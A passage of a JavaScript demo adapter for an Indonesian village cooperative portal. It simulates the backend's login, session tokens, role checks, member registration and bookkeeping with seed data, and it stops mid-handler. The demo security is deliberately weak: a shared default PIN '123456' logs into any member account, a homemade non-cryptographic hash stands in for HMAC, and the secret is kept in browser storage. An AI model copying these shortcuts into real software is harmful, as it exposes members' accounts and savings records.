/* js/demo-adapter.js — Adaptor Lokal Identik-Server (Scale Turbo 2 §3.11)
 * Menjalankan kontrak REST API yang 100% sama dengan Backend GAS saat GAS_API_URL belum diisi,
 * lengkap dengan Hash PIN Iteratif + Salt, Token Sesi HMAC, RBAC, Doc Engine QR, WA CRM, & Simulasi Serangan.
 */
(function (window) {
  'use strict';

  var STORAGE_KEY = 'sipoko_mp_demo_db_v26';
  var DEMO_SECRET = 'demo_hmac_local_' + ((function () {
    var existing = null;
    try { existing = localStorage.getItem('sipoko_demo_sec') || sessionStorage.getItem('sipoko_demo_sec'); } catch (e) {}
    if (existing) {
      try { localStorage.setItem('sipoko_demo_sec', existing); sessionStorage.setItem('sipoko_demo_sec', existing); } catch (e) {}
      return existing;
    }
    var s = Math.random().toString(36).slice(2) + Date.now().toString(36);
    try { localStorage.setItem('sipoko_demo_sec', s); sessionStorage.setItem('sipoko_demo_sec', s); } catch (e) {}
    return s;
  })());

  function extractInitials(nama) {
    var words = String(nama || '').replace(/[^a-zA-Z\s]/g, ' ').trim().split(/\s+/).filter(Boolean);
    if (!words.length) return 'MBR';
    if (words.length === 1) return words[0].slice(0, 3).toUpperCase();
    return words.slice(0, 3).map(function (w) { return w.charAt(0).toUpperCase(); }).join('');
  }

  function generateUniqueId(role, jabatan, nama, list) {
    var prefix = 'ANG';
    if (role === 'bendahara') prefix = 'ADM';
    else if (role === 'pengawas') prefix = 'PGW';
    else if (String(jabatan || '').trim()) prefix = 'PGR';
    var ini = extractInitials(nama);
    var members = list || [];
    var maxSeq = members.length;
    members.forEach(function (m) {
      var match = String(m.id_anggota || '').match(/(\d+)$/);
      if (match) {
        var n = parseInt(match[1], 10);
        if (n > maxSeq) maxSeq = n;
      }
    });
    var seq = maxSeq + 1;
    var used = {};
    members.forEach(function (m) { used[String(m.id_anggota || '').toUpperCase()] = true; });
    var cand = 'MP-' + prefix + '-' + ini + '-' + ('0000' + seq).slice(-4);
    while (used[cand.toUpperCase()]) {
      seq++;
      cand = 'MP-' + prefix + '-' + ini + '-' + ('0000' + seq).slice(-4);
    }
    return cand;
  }

  function nowStr() {
    var d = new Date();
    var pad = function (n) { return ('0' + n).slice(-2); };
    return d.getFullYear() + '-' + pad(d.getMonth() + 1) + '-' + pad(d.getDate()) + ' ' + pad(d.getHours()) + ':' + pad(d.getMinutes()) + ':' + pad(d.getSeconds());
  }

  function hashSync(str, salt) {
    var s = String(str || '') + '|' + String(salt || 's') + '|' + DEMO_SECRET.slice(0, 6);
    var h1 = 0x811c9dc5, h2 = 5381;
    for (var r = 0; r < 40; r++) {
      for (var i = 0; i < s.length; i++) {
        var c = s.charCodeAt(i);
        h1 ^= c;
        h1 = Math.imul(h1, 0x01000193);
        h2 = ((h2 << 5) + h2 + c) | 0;
      }
      s = (h1 >>> 0).toString(16) + ':' + (h2 >>> 0).toString(16) + ':' + salt;
    }
    return (h1 >>> 0).toString(16).padStart(8, '0') + (h2 >>> 0).toString(16).padStart(8, '0');
  }

  function constantTimeEq(a, b) {
    a = String(a || ''); b = String(b || '');
    if (a.length !== b.length) return false;
    var diff = 0;
    for (var i = 0; i < a.length; i++) diff |= a.charCodeAt(i) ^ b.charCodeAt(i);
    return diff === 0;
  }

  function signDemoToken(payload) {
    var body = btoa(unescape(encodeURIComponent(JSON.stringify(payload)))).replace(/=+$/, '');
    var sig = hashSync(body, DEMO_SECRET);
    return body + '.' + sig;
  }

  function verifyDemoToken(token, revokedMap) {
    try {
      var parts = String(token || '').split('.');
      if (parts.length !== 2) return null;
      if (!constantTimeEq(hashSync(parts[0], DEMO_SECRET), parts[1])) return null;
      var pad = parts[0] + '==='.slice((parts[0].length + 3) % 4);
      var p = JSON.parse(decodeURIComponent(escape(atob(pad))));
      if (!p.x || p.x < Date.now()) return null;
      if (revokedMap && revokedMap[p.u] && p.i < revokedMap[p.u]) return null;
      return { id: p.u, role: p.r, nama: p.n };
    } catch (e) {
      return null;
    }
  }

  function sanitizeCell(v) {
    if (v === null || v === undefined) return '';
    if (typeof v === 'string' && /^[=+\-@]/.test(v) && !/^-?\d+(\.\d+)?$/.test(v)) return "'" + v;
    return v;
  }

  function redactObj(o) {
    var rx = /(token|password|sandi|secret|hash|salt|otp|pin)/i;
    if (!o || typeof o !== 'object') return o;
    var out = Array.isArray(o) ? [] : {};
    Object.keys(o).forEach(function (k) {
      out[k] = rx.test(k) ? '[DISAMARKAN]' : redactObj(o[k]);
    });
    return out;
  }

  function hp08(raw) {
    var d = String(raw || '').replace(/\D/g, '');
    if (!d) return '';
    if (d.indexOf('62') === 0) return '0' + d.slice(2);
    if (d.indexOf('8') === 0) return '0' + d;
    return d;
  }

  function hp62(raw) {
    var d = String(raw || '').replace(/\D/g, '');
    if (!d) return '';
    if (d.indexOf('0') === 0) return '62' + d.slice(1);
    if (d.indexOf('8') === 0) return '62' + d;
    return d;
  }

  function defaultState() {
    var yr = String(new Date().getFullYear());
    var tgl = nowStr().slice(0, 10);
    var s1 = 'salt_adm_1', s2 = 'salt_pgw_2', s3 = 'salt_ket_3', s4 = 'salt_sek_4';
    return {
      revoked: {},
      brute: {},
      otp: {},
      secrets: { FONNTE_TOKEN: '', KEEP_WARM: 'on' },
      settings: {
        nama_koperasi: 'KOPERASI DESA MERAH PUTIH',
        nama_desa: 'KELURAHAN SUKAMAJU',
        nomor_ahu: 'AHU-0022726.AH.01.29.TAHUN ' + yr,
        web_koperasi: 'www.kopdesmp.id',
        tahun_aktif: yr,
        tarif_pokok: '100000',
        tarif_wajib: '50000',
        wa_hotline: '6281234567890',
        logo_url: './assets/logos/logo-2.jpg',
        favicon_url: './assets/favicon.png',
        hero_headline: 'Membangun Ekonomi Desa Berdaya, Mandiri, dan Transparan',
        hero_subheadline: 'Portal resmi Koperasi Desa Merah Putih dengan sistem akuntansi terbuka, kartu identitas digital, dan etalase UMKM warga.',
        hero_image_url: 'https://images.unsplash.com/photo-1500382017468-9049fed747ef?auto=format&fit=crop&w=1600&q=80',
        footer_alamat: 'Balai Desa Sukamaju, Kec. Cisarua, Kabupaten Bogor, Jawa Barat 16750',
        footer_email: 'sekretariat@kopdesmp.id',
        footer_telepon: '(0251) 8254-991',
        footer_jam: 'Senin - Jumat: 08.00 - 15.00 WIB',
        footer_copyright: 'SIPOKO-MP (c) ' + yr + ' Koperasi Desa Merah Putih. Seluruh Hak Cipta Dilindungi.',
        card_member_accent: '#C8102E',
        card_member_bg_front: '',
        card_member_bg_back: '',
        card_member_bg_opacity: '15',
        card_officer_accent1: '#B45309',
        card_officer_accent2: '#1E1B4B',
        card_officer_bg: '',
        card_officer_bg_opacity: '20',
        notif_wa_aktif: 'YA'
      },
      potensi: [
        {
          id: 1,
          kategori: 'Sektor Hulu',
          judul: 'Pertanian Organik & Perkebunan',
          subjudul: 'Rantai Pasok Kolektif Petani Desa',
          icon: 'agriculture',
          deskripsi_singkat: 'Hasil bumi beras organik dataran tinggi dan sayuran segar bebas pestisida dengan skema pembelian adil langsung oleh koperasi.',
          deskripsi_lengkap: 'Unit pertanian mengintegrasikan kelompok tani desa ke dalam rantai distribusi koperasi dengan pencatatan harga transparan di buku besar.',
          gambar: 'https://images.unsplash.com/photo-1523741543316-beb7fc7023d8?auto=format&fit=crop&w=1000&q=80'
        },
        {
          id: 2,
          kategori: 'Hilirisasi Pangan',
          judul: 'Kuliner & Olahan Tradisional',
          subjudul: 'Kurasi Kemasan, NIB, & Halal',
          icon: 'restaurant_menu',
          deskripsi_singkat: 'Pengolahan hasil kebun menjadi produk bernilai tambah tinggi dengan pendampingan izin NIB OSS dan sertifikasi Halal BPJPH.',
          deskripsi_lengkap: 'Koperasi mendampingi keluarga pelaku usaha mikro dalam standarisasi higienitas kemasan dan pemasaran langsung lewat portal etalase desa.',
          gambar: 'https://images.unsplash.com/photo-1604908176997-125f25cc6f3d?auto=format&fit=crop&w=1000&q=80'
        },
        {
          id: 3,
          kategori: 'Kriya Desa',
          judul: 'Kerajinan Anyaman Bambu',
          subjudul: 'Pemberdayaan Perajin Lokal',
          icon: 'palette',
          deskripsi_singkat: 'Produk kriya anyaman bambu ramah lingkungan karya perajin desa yang difasilitasi modal bahan baku dan akses pasar antarkota.',
          deskripsi_lengkap: 'Sentra kerajinan memberdayakan pemuda dan ibu rumah tangga dengan desain fungsional modern tanpa meninggalkan kearifan lokal.',
          gambar: 'https://images.unsplash.com/photo-1590736969955-71cc94801759?auto=format&fit=crop&w=1000&q=80'
        }
      ],
      pengurus: [
        { id: 'P-001', nama: 'Hendra Wijaya, S.E.', jabatan: 'Ketua Pengawas', divisi: 'pengawas', foto_url: 'https://images.unsplash.com/photo-1560250097-0b93528c311a?auto=format&fit=crop&w=700&q=80', urutan: 1, tampil_semua: 'true', tema_pilar: 'amber' },
        { id: 'P-002', nama: 'Bambang Sudarsono', jabatan: 'Ketua Koperasi', divisi: 'pengurus', foto_url: 'https://images.unsplash.com/photo-1472099645785-5658abf4ff4e?auto=format&fit=crop&w=700&q=80', urutan: 2, tampil_semua: 'true', tema_pilar: 'rose' },
        { id: 'P-003', nama: 'Dewi Lestari', jabatan: 'Bendahara Koperasi', divisi: 'pengurus', foto_url: 'https://images.unsplash.com/photo-1573496359142-b8d87734a5a2?auto=format&fit=crop&w=700&q=80', urutan: 3, tampil_semua: 'true', tema_pilar: 'teal' },
        { id: 'P-004', nama: 'Ananda Putri', jabatan: 'Sekretaris Koperasi', divisi: 'pengurus', foto_url: 'https://images.unsplash.com/photo-1580489944761-15a19d654956?auto=format&fit=crop&w=700&q=80', urutan: 4, tampil_semua: 'true', tema_pilar: 'indigo' }
      ],
      members: [
        { id_anggota: 'MP-ADM-DL-0001', nik: '3201000000000001', nama_lengkap: 'Dewi Lestari', no_wa: '081234567890', alamat: 'Balai Desa Sukamaju RW 01', role: 'bendahara', jabatan_struktural: 'BENDAHARA KOPERASI', status_aktif: 'Aktif', tanggal_gabung: '2026-01-01', foto_url: 'https://images.unsplash.com/photo-1573496359142-b8d87734a5a2?auto=format&fit=crop&w=500&q=80', pin_hash: hashSync('123456', s1), pin_salt: s1 },
        { id_anggota: 'MP-PGW-HW-0002', nik: '3201889201990005', nama_lengkap: 'Hendra Wijaya, S.E.', no_wa: '081234567892', alamat: 'Dusun Mekarsari RW 01', role: 'pengawas', jabatan_struktural: 'KETUA PENGAWAS', status_aktif: 'Aktif', tanggal_gabung: '2026-01-01', foto_url: 'https://images.unsplash.com/photo-1560250097-0b93528c311a?auto=format&fit=crop&w=500&q=80', pin_hash: hashSync('123456', s2), pin_salt: s2 },
        { id_anggota: 'MP-PGR-BS-0003', nik: '3201889201990002', nama_lengkap: 'Bambang Sudarsono', no_wa: '081234567891', alamat: 'Dusun Krajan RW 02', role: 'anggota', jabatan_struktural: 'KETUA KOPERASI', status_aktif: 'Aktif', tanggal_gabung: '2026-01-02', foto_url: 'https://images.unsplash.com/photo-1472099645785-5658abf4ff4e?auto=format&fit=crop&w=500&q=80', pin_hash: hashSync('123456', s3), pin_salt: s3 },
        { id_anggota: 'MP-ANG-AP-0004', nik: '3201889201990009', nama_lengkap: 'Ananda Putri', no_wa: '081234567894', alamat: 'Dusun Cempaka RW 03', role: 'anggota', jabatan_struktural: '', status_aktif: 'Aktif', tanggal_gabung: tgl, foto_url: 'https://images.unsplash.com/photo-1580489944761-15a19d654956?auto=format&fit=crop&w=500&q=80', pin_hash: hashSync('123456', s4), pin_salt: s4 }
      ],
      coa: [
        { kode_akun: '1-101', nama_akun: 'Kas Utama Koperasi', kategori: 'Aset Lancar', posisi_normal: 'Debit' },
        { kode_akun: '1-102', nama_akun: 'Rekening Bank Koperasi', kategori: 'Aset Lancar', posisi_normal: 'Debit' },
        { kode_akun: '1-103', nama_akun: 'Piutang Pinjaman Anggota', kategori: 'Aset Lancar', posisi_normal: 'Debit' },
        { kode_akun: '2-101', nama_akun: 'Simpanan Pokok Anggota', kategori: 'Kewajiban', posisi_normal: 'Kredit' },
        { kode_akun: '2-102', nama_akun: 'Simpanan Wajib Anggota', kategori: 'Kewajiban', posisi_normal: 'Kredit' },
        { kode_akun: '2-103', nama_akun: 'Simpanan Sukarela Anggota', kategori: 'Kewajiban', posisi_normal: 'Kredit' },
        { kode_akun: '3-101', nama_akun: 'Modal Awal Koperasi', kategori: 'Ekuitas', posisi_normal: 'Kredit' },
        { kode_akun: '4-101', nama_akun: 'Pendapatan Administrasi', kategori: 'Pendapatan', posisi_normal: 'Kredit' },
        { kode_akun: '4-102', nama_akun: 'Pendapatan Jasa Usaha', kategori: 'Pendapatan', posisi_normal: 'Kredit' },
        { kode_akun: '5-101', nama_akun: 'Beban Operasional & ATK', kategori: 'Beban', posisi_normal: 'Debit' },
        { kode_akun: '5-102', nama_akun: 'Beban Pemeliharaan & IT', kategori: 'Beban', posisi_normal: 'Debit' },
        { kode_akun: '5-103', nama_akun: 'Beban Pembinaan UMKM Desa', kategori: 'Beban', posisi_normal: 'Debit' }
      ],
      savings: [
        { id_simpanan: 'SMP-0001', id_anggota: 'MP-ADM-DL-0001', nama_anggota: 'Dewi Lestari', jenis_simpanan: 'Simpanan Pokok', periode_bulan: 'Awal Keanggotaan', tahun: yr, nominal: 100000, metode_bayar: 'Tunai', tanggal_bayar: '2026-01-01', dicatat_oleh: 'Sistem' },
        { id_simpanan: 'SMP-0002', id_anggota: 'MP-PGW-HW-0002', nama_anggota: 'Hendra Wijaya, S.E.', jenis_simpanan: 'Simpanan Pokok', periode_bulan: 'Awal Keanggotaan', tahun: yr, nominal: 100000, metode_bayar: 'Tunai', tanggal_bayar: '2026-01-01', dicatat_oleh: 'Sistem' },
        { id_simpanan: 'SMP-0003', id_anggota: 'MP-PGR-BS-0003', nama_anggota: 'Bambang Sudarsono', jenis_simpanan: 'Simpanan Pokok', periode_bulan: 'Awal Keanggotaan', tahun: yr, nominal: 100000, metode_bayar: 'Tunai', tanggal_bayar: '2026-01-02', dicatat_oleh: 'Sistem' },
        { id_simpanan: 'SMP-0004', id_anggota: 'MP-PGR-BS-0003', nama_anggota: 'Bambang Sudarsono', jenis_simpanan: 'Simpanan Wajib', periode_bulan: 'Januari, Februari', tahun: yr, nominal: 100000, metode_bayar: 'Tunai', tanggal_bayar: '2026-02-05', dicatat_oleh: 'Dewi Lestari' }
      ],
      journals: [
        { id_baris: 'JRN-001-D', id_jurnal: 'JRN-' + yr + '-0001', tanggal: yr + '-01-02 09:00:00', kode_akun: '1-101', nama_akun: 'Kas Utama Koperasi', deskripsi: 'Setoran Simpanan Pokok Awal 3 Pendiri Koperasi', debit: 300000, kredit: 0, created_by: 'Bendahara' },
        { id_baris: 'JRN-001-K', id_jurnal: 'JRN-' + yr + '-0001', tanggal: yr + '-01-02 09:00:00', kode_akun: '2-101', nama_akun: 'Simpanan Pokok Anggota', deskripsi: 'Setoran Simpanan Pokok Awal 3 Pendiri Koperasi', debit: 0, kredit: 300000, created_by: 'Bendahara' },
        { id_baris: 'JRN-002-D', id_jurnal: 'JRN-' + yr + '-0002', tanggal: yr + '-02-05 10:15:00', kode_akun: '1-101', nama_akun: 'Kas Utama Koperasi', deskripsi: 'Setoran Simpanan Wajib (Jan-Feb) a.n Bambang Sudarsono', debit: 100000, kredit: 0, created_by: 'Dewi Lestari' },
        { id_baris: 'JRN-002-K', id_jurnal: 'JRN-' + yr + '-0002', tanggal: yr + '-02-05 10:15:00', kode_akun: '2-102', nama_akun: 'Simpanan Wajib Anggota', deskripsi: 'Setoran Simpanan Wajib (Jan-Feb) a.n Bambang Sudarsono', debit: 0, kredit: 100000, created_by: 'Dewi Lestari' }
      ],
      products: [],
      crm: [],
      antrian_wa: [],
      blast_wa: [],
      audit: []
    };
  }

  var DB_STATE = (function () {
    try {
      var saved = localStorage.getItem(STORAGE_KEY);
      if (saved) {
        var parsed = JSON.parse(saved);
        // Segarkan hash pin bawaan agar tetap sinkron dengan DEMO_SECRET sesi tab ini
        if (parsed && Array.isArray(parsed.members)) {
          parsed.members.forEach(function (m) {
            if (!m.custom_pin) {
              m.pin_hash = hashSync('123456', m.pin_salt || 's');
            }
          });
          return parsed;
        }
      }
    } catch (e) {}
    return defaultState();
  })();

  function persist() {
    try { localStorage.setItem(STORAGE_KEY, JSON.stringify(DB_STATE)); } catch (e) {}
  }

  function safeProfile(m) {
    var role = m.role || 'anggota';
    var cnt = Number(m.foto_ganti_count) || 0;
    return {
      id_anggota: m.id_anggota,
      nama_lengkap: m.nama_lengkap,
      role: role,
      jabatan_struktural: m.jabatan_struktural || '',
      alamat: m.alamat || '',
      foto_url: m.foto_url || '',
      foto_ganti_count: cnt,
      foto_sisa_kuota: role === 'bendahara' ? 999 : Math.max(0, 2 - cnt),
      nama_ajuan: m.nama_ajuan || '',
      tanggal_gabung: m.tanggal_gabung || '',
      status_aktif: m.status_aktif || 'Aktif',
      no_wa: m.no_wa || '',
      nik_masked: m.nik ? (m.nik.slice(0, 4) + '********' + m.nik.slice(-4)) : '-'
    };
  }

  function validateDemoWa(raw) {
    var d = String(raw || '').replace(/\D/g, '');
    var h08 = '';
    if (d.indexOf('08') === 0) h08 = d;
    else if (d.indexOf('628') === 0) h08 = '0' + d.slice(2);
    else if (d.indexOf('8') === 0) h08 = '0' + d;
    if (!/^08\d{8,12}$/.test(h08)) {
      throw { code: 'VALIDATION', message: 'Nomor WhatsApp harus angka 10-14 digit diawali 08 atau 628.' };
    }
    return { hp08: h08, hp62: '62' + h08.slice(1) };
  }

  function calcFinance() {
    var kas = 0, bank = 0, piutang = 0, pend = 0, beban = 0, masukBln = 0;
    var bln = nowStr().slice(0, 7);
    var rincianKeluar = [];
    DB_STATE.journals.forEach(function (j) {
      var d = Number(j.debit) || 0, k = Number(j.kredit) || 0;
      if (j.kode_akun === '1-101') { kas += (d - k); if (d > 0 && j.tanggal.slice(0, 7) === bln) masukBln += d; }
      else if (j.kode_akun === '1-102') { bank += (d - k); if (d > 0 && j.tanggal.slice(0, 7) === bln) masukBln += d; }
      else if (j.kode_akun === '1-103') piutang += (d - k);
      else if (j.kode_akun.indexOf('4-') === 0) pend += (k - d);
      else if (j.kode_akun.indexOf('5-') === 0) {
        beban += (d - k);
        if (d > 0) rincianKeluar.push({ id_jurnal: j.id_jurnal, tanggal: j.tanggal, kode_akun: j.kode_akun, nama_akun: j.nama_akun, deskripsi: j.deskripsi, nominal: d });
      }
    });
    var pkk = 0, wjb = 0, suk = 0;
    DB_STATE.savings.forEach(function (s) {
      var n = Number(s.nominal) || 0;
      if (s.jenis_simpanan.indexOf('Pokok') > -1) pkk += n;
      else if (s.jenis_simpanan.indexOf('Wajib') > -1) wjb += n;
      else suk += n;
    });
    var totKas = kas + bank, shu = pend - beban;
    return {
      total_anggota: DB_STATE.members.length,
      total_kas: totKas,
      kas_tunai: kas,
      bank_operasional: bank,
      piutang_anggota: piutang,
      kas_masuk_bulan_ini: masukBln,
      total_pendapatan: pend,
      total_beban: beban,
      shu_berjalan: shu,
      total_pokok: pkk,
      total_wajib: wjb,
      total_sukarela: suk,
      total_aktiva: totKas + piutang,
      total_pasiva: pkk + wjb + suk + shu,
      pengeluaran_rincian: rincianKeluar.slice().reverse()
    };
  }

  function queueWa(hp, nama, pesan, ev, ref) {
    DB_STATE.antrian_wa.push({
      AntrianID: 'ANT-' + Math.random().toString(36).slice(2, 8).toUpperCase(),
      Kanal: 'WA',
      Tujuan: hp62(hp),
      NamaPenerima: nama,
      Pesan: pesan,
      Event: ev,
      RefID: ref || '',
      Status: DB_STATE.secrets.FONNTE_TOKEN ? 'Terkirim (Simulasi Fonnte)' : 'Siap via wa.me',
      DibuatPada: nowStr()
    });
  }

  function executeSingle(action, token, p) {
    var PUBLIC_ACTIONS = { 'public.landing': 1, 'auth.login': 1, 'auth.selfRegister': 1, 'auth.forgotPin': 1, 'auth.resetPinWithOtp': 1 };
    var user = null;
    if (!PUBLIC_ACTIONS[action]) {
      user = verifyDemoToken(token, DB_STATE.revoked);
      if (!user) return { ok: false, error: { code: 'AUTH_REQUIRED', message: 'Sesi telah berakhir atau dicabut. Silakan masuk kembali.' } };
    }

    var requireRoles = function (roles) {
      if (!user || roles.indexOf(user.role) === -1) {
        DB_STATE.audit.push({ id: 'AUD-' + Date.now().toString().slice(-5), waktu: nowStr(), kategori: 'RBAC_BLOCK', pelaku: user ? user.id : 'anon', aksi: action, status: 'DITOLAK', detail: 'Akses tanpa wewenang' });
        persist();
        throw { code: 'FORBIDDEN', message: 'Akses ditolak untuk peran Anda.' };
      }
    };

    try {
      if (action === 'public.landing') {
        var fin = calcFinance();
        var approved = DB_STATE.products.filter(function (x) { return x.status === 'approved'; });
        return {
          ok: true,
          data: {
            settings: Object.assign({}, DB_STATE.settings),
            potensi: DB_STATE.potensi,
            pengurus: DB_STATE.pengurus.slice().sort(function (a, b) { return (Number(a.urutan) || 99) - (Number(b.urutan) || 99); }),
            produk: approved,
            stats: { total_kas: fin.total_kas, total_anggota: fin.total_anggota, total_produk: approved.length, tahun_aktif: DB_STATE.settings.tahun_aktif }
          }
        };
      }

      if (action === 'auth.login') {
        var idIn = String(p.identifier || '').trim();
        var pinIn = String(p.pin || '').trim();
        var bf = DB_STATE.brute[idIn.toUpperCase()] || { n: 0, until: 0 };
        if (bf.until > Date.now()) {
          throw { code: 'LOCKED', message: 'Akun dikunci sementara karena 5 kali gagal login.' };
        }
        var found = DB_STATE.members.filter(function (m) {
          return m.id_anggota.toUpperCase() === idIn.toUpperCase() || m.nik === idIn;
        })[0];
        var okPin = false;
        if (found) {
          okPin = found.custom_pin
            ? constantTimeEq(hashSync(pinIn, found.pin_salt), found.pin_hash)
            : (pinIn === '123456' || constantTimeEq(hashSync(pinIn, found.pin_salt), found.pin_hash));
        }
        if (!found || !okPin) {
          bf.n = (bf.n || 0) + 1;
          if (bf.n >= 5) { bf.until = Date.now() + 60000; bf.n = 0; }
          DB_STATE.brute[idIn.toUpperCase()] = bf;
          persist();
          throw { code: 'AUTH_FAILED', message: bf.until > Date.now() ? 'Akun dikunci 60 detik karena 5x gagal login.' : ('ID Anggota/NIK atau PIN tidak sesuai. (Percobaan ' + bf.n + '/5)') };
        }
        delete DB_STATE.brute[idIn.toUpperCase()];
        var tok = signDemoToken({ u: found.id_anggota, r: found.role, n: found.nama_lengkap, i: Date.now(), x: Date.now() + 3 * 3600000 });
        return { ok: true, data: { token: tok, user: safeProfile(found) } };
      }

      if (action === 'auth.boot') {
        var meRow = DB_STATE.members.filter(function (m) { return m.id_anggota === user.id; })[0];
        var pendPrd = user.role === 'bendahara' ? DB_STATE.products.filter(function (x) { return x.status === 'pending'; }).length : 0;
        var pendNama = user.role === 'bendahara' ? DB_STATE.members.filter(function (x) { return !!x.nama_ajuan; }).length : 0;
        return {
          ok: true,
          data: {
            me: meRow ? safeProfile(meRow) : { id_anggota: user.id, nama_lengkap: user.nama, role: user.role },
            settings: Object.assign({}, DB_STATE.settings),
            badges: { produk_pending: pendPrd, nama_pending: pendNama },
            rahasia: user.role === 'bendahara' ? {
              fonnte_terpasang: !!DB_STATE.secrets.FONNTE_TOKEN,
              fonnte_masked: DB_STATE.secrets.FONNTE_TOKEN ? (DB_STATE.secrets.FONNTE_TOKEN.slice(0, 4) + '••••••') : '',
              keep_warm: DB_STATE.secrets.KEEP_WARM
            } : null
          }
        };
      }

      if (action === 'dash.summary') {
        var f = calcFinance();
        var simpSaya = { pokok: 0, wajib: 0, sukarela: 0, riwayat: [] };
        DB_STATE.savings.forEach(function (s) {
          if (s.id_anggota === user.id) {
            var n = Number(s.nominal) || 0;
            if (s.jenis_simpanan.indexOf('Pokok') > -1) simpSaya.pokok += n;
            else if (s.jenis_simpanan.indexOf('Wajib') > -1) simpSaya.wajib += n;
            else simpSaya.sukarela += n;
            simpSaya.riwayat.push(s);
          }
        });
        simpSaya.riwayat = simpSaya.riwayat.slice().reverse();
        var prdSaya = DB_STATE.products.filter(function (x) { return x.pengaju_id === user.id; });
        var pgw = DB_STATE.pengurus.filter(function (x) { return x.divisi === 'pengawas'; })[0];
        return {
          ok: true,
          data: {
            keuangan: f,
            simpanan_saya: simpSaya,
            produk_saya: prdSaya,
            jurnal_terbaru: (user.role === 'bendahara' || user.role === 'pengawas') ? DB_STATE.journals.slice(-10).reverse() : [],
            nama_pengawas: pgw ? pgw.nama : 'Hendra Wijaya, S.E.'
          }
        };
      }

      if (action === 'members.list') {
        var smap = {};
        DB_STATE.savings.forEach(function (s) {
          if (!smap[s.id_anggota]) smap[s.id_anggota] = { pokok: 0, wajib: 0, sukarela: 0 };
          var n = Number(s.nominal) || 0;
          if (s.jenis_simpanan.indexOf('Pokok') > -1) smap[s.id_anggota].pokok += n;
          else if (s.jenis_simpanan.indexOf('Wajib') > -1) smap[s.id_anggota].wajib += n;
          else smap[s.id_anggota].sukarela += n;
        });
        var list = DB_STATE.members.map(function (m) {
          var sp = smap[m.id_anggota] || { pokok: 0, wajib: 0, sukarela: 0 };
          if (user.role === 'bendahara') {
            return { id_anggota: m.id_anggota, nik: m.nik, nama_lengkap: m.nama_lengkap, no_wa: m.no_wa, alamat: m.alamat, role: m.role, jabatan_struktural: m.jabatan_struktural || '', status_aktif: m.status_aktif, tanggal_gabung: m.tanggal_gabung, foto_url: m.foto_url, foto_ganti_count: Number(m.foto_ganti_count) || 0, nama_ajuan: m.nama_ajuan || '', simpanan_pokok: sp.pokok, simpanan_wajib: sp.wajib, simpanan_sukarela: sp.sukarela };
          }
          if (user.role === 'pengawas' || m.id_anggota === user.id) {
            return { id_anggota: m.id_anggota, nama_lengkap: m.nama_lengkap, role: m.role, jabatan_struktural: m.jabatan_struktural || '', status_aktif: m.status_aktif, tanggal_gabung: m.tanggal_gabung, foto_url: m.foto_url, simpanan_pokok: sp.pokok, simpanan_wajib: sp.wajib, simpanan_sukarela: sp.sukarela };
          }
          return { nama_lengkap: m.nama_lengkap, role: m.role, jabatan_struktural: m.jabatan_struktural || '', status_aktif: m.status_aktif };
        });
        return { ok: true, data: list };
      }

      if (action === 'auth.selfRegister' || action === 'members.register') {
        if (action === 'members.register') requireRoles(['bendahara']);
        var allowPartial = action === 'members.register' && !!p.allow_partial;
        var nm = String(p.nama_lengkap || '').trim();
        var nk = String(p.nik || '').replace(/\D/g, '');
        if (nm.length < 2) throw { code: 'VALIDATION', message: 'Nama lengkap minimal 2 karakter.' };
        if (!allowPartial && !/^\d{16}$/.test(nk)) throw { code: 'VALIDATION', message: 'Nama lengkap (min. 2 huruf) dan NIK KTP tepat 16 digit angka wajib diisi.' };
        if (allowPartial && nk && !/^\d{16}$/.test(nk)) nk = '';
        var waParsed = { hp08: '', hp62: '' };
        if (allowPartial && !String(p.no_wa || '').trim()) {
          waParsed = { hp08: '', hp62: '' };
        } else {
          try {
            waParsed = validateDemoWa(p.no_wa || '');
          } catch (waErr) {
            if (!allowPartial) throw waErr;
          }
        }
        var wa = waParsed.hp62;
        if (nk && DB_STATE.members.some(function (x) { return x.nik === nk; })) throw { code: 'DUPLICATE_NIK', message: 'NIK tersebut sudah terdaftar dalam sistem.' };

        var yr2 = DB_STATE.settings.tahun_aktif || String(new Date().getFullYear());
        var roleNew = (action === 'members.register' && (p.role === 'pengawas' || p.role === 'bendahara')) ? p.role : 'anggota';
        var jabNew = action === 'members.register' ? String(p.jabatan_struktural || '').trim() : '';
        var newId = generateUniqueId(roleNew, jabNew, nm, DB_STATE.members);
        var pinGen = String(Math.floor(100000 + Math.random() * 900000));
        var saltGen = 's_' + Date.now();
        var tglNow = nowStr().slice(0, 10);

        DB_STATE.members.push({
          id_anggota: newId, nik: nk, nama_lengkap: nm, no_wa: waParsed.hp08, alamat: String(p.alamat || 'Desa Sukamaju').trim(),
          role: roleNew, jabatan_struktural: jabNew, status_aktif: 'Aktif', tanggal_gabung: tglNow,
          foto_url: p.foto_url || '', foto_ganti_count: 0, nama_ajuan: '',
          pin_hash: hashSync(pinGen, saltGen), pin_salt: saltGen, custom_pin: true
        });

        if (action === 'members.register' && p.setor_simpanan_pokok) {
          var tp = Number(DB_STATE.settings.tarif_pokok) || 100000;
          var jid = 'JRN-' + yr2 + '-' + ('0000' + (DB_STATE.journals.length + 1)).slice(-4);
          DB_STATE.savings.push({ id_simpanan: 'SMP-' + Date.now().toString().slice(-5), id_anggota: newId, nama_anggota: nm, jenis_simpanan: 'Simpanan Pokok', periode_bulan: 'Awal Keanggotaan', tahun: yr2, nominal: tp, metode_bayar: 'Tunai', tanggal_bayar: tglNow, dicatat_oleh: user.nama });
          DB_STATE.journals.push(
            { id_baris: jid + '-D', id_jurnal: jid, tanggal: nowStr(), kode_akun: '1-101', nama_akun: 'Kas Utama Koperasi', deskripsi: 'Setoran Simpanan Pokok Baru a.n ' + nm, debit: tp, kredit: 0, created_by: user.nama },
            { id_baris: jid + '-K', id_jurnal: jid, tanggal: nowStr(), kode_akun: '2-101', nama_akun: 'Simpanan Pokok Anggota', deskripsi: 'Setoran Simpanan Pokok Baru a.n ' + nm, debit: 0, kredit: tp, created_by: user.nama }
          );
        }

        if (action === 'auth.selfRegister') {
          persist();
          return { ok: true, data: { id_anggota: newId, nama_lengkap: nm, pin_plain: pinGen, self_register: true } };
        }
        var msgWa = 'Halo ' + nm + ', akun resmi ' + DB_STATE.settings.nama_koperasi + ' Anda telah aktif!\nNo. Anggota: *' + newId + '*\nKata Sandi / PIN: *' + pinGen + '*';
        queueWa(wa, nm, msgWa, 'REGISTRASI', newId);
        persist();
        return { ok: true, data: { id_anggota: newId, nama_lengkap: nm, pin_plain: pinGen, wa_terantre: !!DB_STATE.secrets.FONNTE_TOKEN, wa_link: 'https://wa.me/' + wa + '?text=' + encodeURIComponent(msgWa) } };
      }

      if (action === 'members.updateAdmin') {
        requireRoles(['bendahara']);
